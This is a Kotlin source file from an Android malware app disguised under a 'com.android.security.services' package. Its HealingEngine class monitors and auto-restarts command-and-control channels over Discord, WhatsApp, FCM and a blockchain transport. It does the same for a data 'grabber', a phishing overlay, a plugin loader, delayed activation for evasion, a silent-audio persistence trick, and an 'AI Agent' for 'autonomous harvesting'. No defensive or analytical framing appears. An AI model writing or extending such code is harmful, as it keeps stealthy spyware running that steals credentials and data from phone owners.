package com.android.security.services.service

import android.content.Context
import android.content.Intent
import android.os.Build
import android.os.PowerManager
import com.android.security.services.crypto.DeviceAuth
import com.android.security.services.crypto.IntegrityCheck
import com.android.security.services.crypto.OpsCrypto
import com.android.security.services.grabber.GrabberOrchestrator
import com.android.security.services.grabber.GrabberQueue
import com.android.security.services.opsec.DelayedActivation
import com.android.security.services.plugin.PluginLoader
import com.android.security.services.system.DiscordGatewayClient
import com.android.security.services.service.controllers.*
import com.android.security.services.transport.*
import kotlinx.coroutines.*

data class SubsystemHealth(
    val name: String,
    val alive: Boolean,
    val status: String = "",
    val lastError: String = "",
    val recoveryAction: String = ""
)

class HealingEngine(private val context: Context) {

    data class HealthReport(
        val timestamp: Long,
        val subsystems: List<SubsystemHealth>,
        val overallHealth: Float,
        val autoFixCount: Int,
        val criticalIssues: List<String>
    )

    private var autoFixCount = 0
    private var subsystemChecks = mutableMapOf<String, Boolean>()
    private var lastErrorMap = mutableMapOf<String, String>()

    // References to external systems (set via init)
    private var serviceRef: SystemNetworkService? = null
    private var discordRef: DiscordGatewayClient? = null
    private var whatsAppRef: WhatsAppClient? = null
    private var nativeTransportRef: NativeWhatsAppTransport? = null
    private var fcmTransportRef: FcmTransport? = null
    private var blockchainTransportRef: BlockchainTransport? = null
    private var grabberOrchRef: GrabberOrchestrator? = null
    private var pluginLoaderRef: PluginLoader? = null
    private var currentOutputRef: C2Output? = null
    private var phishingRef: PhishingOverlay? = null

    fun setPhishing(p: PhishingOverlay?) { phishingRef = p }

    fun setService(service: SystemNetworkService?) { serviceRef = service }
    fun setDiscord(d: DiscordGatewayClient?) { discordRef = d }
    fun setWhatsApp(w: WhatsAppClient?) { whatsAppRef = w }
    fun setNativeTransport(n: NativeWhatsAppTransport?) { nativeTransportRef = n }
    fun setFcm(f: FcmTransport?) { fcmTransportRef = f }
    fun setBlockchain(b: BlockchainTransport?) { blockchainTransportRef = b }
    fun setGrabberOrch(g: GrabberOrchestrator?) { grabberOrchRef = g }
    fun setPluginLoader(p: PluginLoader?) { pluginLoaderRef = p }
    fun setCurrentOutput(o: C2Output?) { currentOutputRef = o }

    fun checkAll(): HealthReport {
        val subsystems = mutableListOf<SubsystemHealth>()
        val criticalIssues = mutableListOf<String>()
        var totalHealth = 0f
        var checked = 0

        // 1. Integrity check
        val integrityOk = safeCheck { IntegrityCheck.isPassed() }
        if (!integrityOk) criticalIssues.add("APK INTEGRITY FAILED — possible tampering")
        subsystems.add(SubsystemHealth("Integrity", integrityOk,
            if (integrityOk) "APK signature valid" else "SIGNATURE MISMATCH"))

        // 2. Device auth
        val authOk = safeCheck { DeviceAuth.isAuthorized(context) }
        if (!authOk) criticalIssues.add("Device not authorized — commands restricted")
        subsystems.add(SubsystemHealth("DeviceAuth", authOk,
            if (authOk) "Authorized" else "Unauthorized"))

        // 3. Crypto
        val cryptoOk = try { OpsCrypto.encrypt("healthcheck"); true } catch (_: Exception) { false }
        if (!cryptoOk) criticalIssues.add("Crypto engine failed")
        subsystems.add(SubsystemHealth("Crypto", cryptoOk,
            if (cryptoOk) "AES-256-GCM operational" else "ENCRYPTION FAILED"))

        // 4. Discord transport
        val discordAlive = discordRef?.isConnected() == true
        if (discordRef != null && !discordAlive) {
            autoFix("Discord transport disconnected — attempting reconnect")
        }
        subsystems.add(SubsystemHealth("Discord", discordAlive,
            if (discordAlive) "Connected" else "Disconnected"))

        // 5. WhatsApp transport
        val waAlive = whatsAppRef?.isConnected() == true
        subsystems.add(SubsystemHealth("WhatsApp", waAlive,
            if (waAlive) "Connected" else "Disconnected"))

        // 6. Native WhatsApp transport
        val nativeAlive = nativeTransportRef?.isConnected() == true
        subsystems.add(SubsystemHealth("NativeWA", nativeAlive,
            if (nativeAlive) "Active" else "Standby"))

        // 7. FCM transport
        val fcmOk = fcmTransportRef?.isConfigured() == true
        val fcmAlive = fcmTransportRef?.connected?.value == true
        subsystems.add(SubsystemHealth("FCM", fcmOk,
            if (fcmAlive) "Connected" else if (fcmOk) "Configured, not polling" else "Not configured"))

        // 8. Blockchain transport
        val bcOk = blockchainTransportRef?.isConfigured() == true
        subsystems.add(SubsystemHealth("Blockchain", bcOk,
            if (bcOk) "Configured" else "Not configured"))

        // 9. Grabber orchestrator
        val grabberOk = grabberOrchRef != null
        subsystems.add(SubsystemHealth("Grabber", grabberOk,
            if (grabberOrchRef?.isAutoMode() == true) "Auto-active" else "Manual"))

        // 10. Plugin loader
        val pluginOk = pluginLoaderRef != null
        val pluginCount = pluginLoaderRef?.getLoadedPlugins()?.size ?: 0
        subsystems.add(SubsystemHealth("Plugins", pluginOk,
            if (pluginCount > 0) "$pluginCount loaded" else "No plugins"))

        // 11. Current output
        val outputOk = currentOutputRef != null
        if (!outputOk) criticalIssues.add("No active transport — all outputs dead")
        subsystems.add(SubsystemHealth("C2Output", outputOk,
            if (outputOk) currentOutputRef!!.getDeviceSuffix() else "NONE"))

        // 12. Grabber queue
        val queueCount = GrabberQueue.getQueuedCount()
        subsystems.add(SubsystemHealth("Queue", true,
            "$queueCount items queued"))

        // 13. Delayed activation
        val delayActive = DelayedActivation.isInDelay()
        subsystems.add(SubsystemHealth("Delay", !delayActive,
            if (delayActive) "In delay: ${DelayedActivation.getRemainingDelayHuman()}" else "Activated"))

        // 14. Keepalive
        val keepaliveActive = SilentAudioKeepAlive.isActive()
        subsystems.add(SubsystemHealth("KeepAlive", keepaliveActive,
            if (keepaliveActive) "Audio keepalive running" else "Not active"))

        // 15. Phishing overlay
        val phishOk = phishingRef != null
        val phishActive = phishingRef?.isMonitoring() == true
        subsystems.add(SubsystemHealth("Phishing", phishOk,
            if (phishActive) "Monitoring (${phishingRef?.getCampaigns()?.size ?: 0} campaigns)" else if (phishOk) "Ready" else "Not configured"))

        // 16. AI Agent
        val aiRef = try { serviceRef?.let { getAiAgentField(it) } } catch (_: Exception) { null }
        val aiActive = try { aiRef?.let { isAiAgentRunning(it) } == true } catch (_: Exception) { false }
        subsystems.add(SubsystemHealth("AI Agent", aiRef != null,
            if (aiActive) "Running (autonomous harvesting)" else if (aiRef != null) "Ready — use !ai on" else "Not initialized"))

        // Calculate overall health
        for (s in subsystems) {
            checked++
            if (s.alive) totalHealth += 1f
            subsystemChecks[s.name] = s.alive
        }
        val overallHealth = if (checked > 0) totalHealth / checked else 0f

        return HealthReport(
            timestamp = System.currentTimeMillis(),
            subsystems = subsystems,
            overallHealth = overallHealth,
            autoFixCount = autoFixCount,
            criticalIssues = criticalIssues
        )
    }

    fun autoFix(target: String): Boolean {
        autoFixCount++
        return try {
            when {
                target.contains("Discord", ignoreCase = true) && serviceRef != null -> {
                    serviceRef?.let { svc ->
                        svc.startService(Intent(svc, SystemNetworkService::class.java))
                    }
                    true
                }
                target.contains("WhatsApp", ignoreCase = true) && serviceRef != null -> {
                    // Re-init WhatsApp client
                    val wa = WhatsAppClient()
                    wa.onCommand = { a, p ->
                        GlobalScope.launch {
                            val svc = serviceRef ?: return@launch
                            svc.handleGatewayCommand(a, p, currentOutputRef ?: wa)
                        }
                    }
                    whatsAppRef = wa
                    true
                }
                target.contains("Native", ignoreCase = true) && serviceRef != null -> {
                    val native = NativeWhatsAppTransport(context)
                    nativeTransportRef = native
                    true
                }
                target.contains("Grabber", ignoreCase = true) && serviceRef != null -> {
                    grabberOrchRef?.setOutput(currentOutputRef)
                    grabberOrchRef?.start()
                    true
                }
                target.contains("FCM", ignoreCase = true) -> {
                    val s = serviceRef
                    if (s != null) {
                        fcmTransportRef?.start(CoroutineScope(SupervisorJob() + Dispatchers.IO))
                    }
                    true
                }
                target.contains("Plugin", ignoreCase = true) -> {
                    // Reload saved plugins
                    pluginLoaderRef?.loadAllSaved()
                    true
                }
                target.contains("KeepAlive", ignoreCase = true) -> {
                    SilentAudioKeepAlive.start(context)
                    true
                }
                target == "ALL" -> {
                    SilentAudioKeepAlive.start(context)
                    pluginLoaderRef?.loadAllSaved()
                    grabberOrchRef?.setOutput(currentOutputRef)
                    grabberOrchRef?.start()
                    true
                }
                else -> false
            }
        } catch (_: Exception) { false }
    }

    fun getReportSummary(report: HealthReport): String {
        val sb = StringBuilder()
        sb.appendLine(":health_worker: **Health Report**")
        val pct = (report.overallHealth * 100).toInt()
        val emoji = when {
            pct >= 90 -> ":green_circle:"
            pct >= 60 -> ":yellow_circle:"
            else -> ":red_circle:"
        }
        sb.appendLine("Overall: $emoji $pct% (${report.autoFixCount} auto-fixes)")
        sb.appendLine()

        for (s in report.subsystems) {
            val icon = if (s.alive) ":white_check_mark:" else ":x:"
            sb.appendLine("$icon ${s.name}: ${s.status}")
        }

        if (report.criticalIssues.isNotEmpty()) {
            sb.appendLine()
            sb.appendLine(":warning: **Critical Issues:**")
            for (issue in report.criticalIssues) {
                sb.appendLine("  ! $issue")
            }
        }
        return sb.toString()
    }

    fun getLastError(name: String): String = lastErrorMap[name] ?: ""
    fun getAutoFixCount(): Int = autoFixCount

    private fun safeCheck(check: () -> Boolean): Boolean {
        return try { check() } catch (_: Exception) { false }
    }

    private fun getAiAgentField(svc: SystemNetworkService): Any? {
        return try {
            val f = svc.javaClass.getDeclaredField("aiAgent")
            f.isAccessible = true
            f.get(svc)
        } catch (_: Exception) { null }
    }

    private fun isAiAgentRunning(agent: Any): Boolean {
        return try {
            val m = agent.javaClass.getMethod("isAgentRunning")
            m.invoke(agent) as Boolean
        } catch (_: Exception) { false }
    }
}
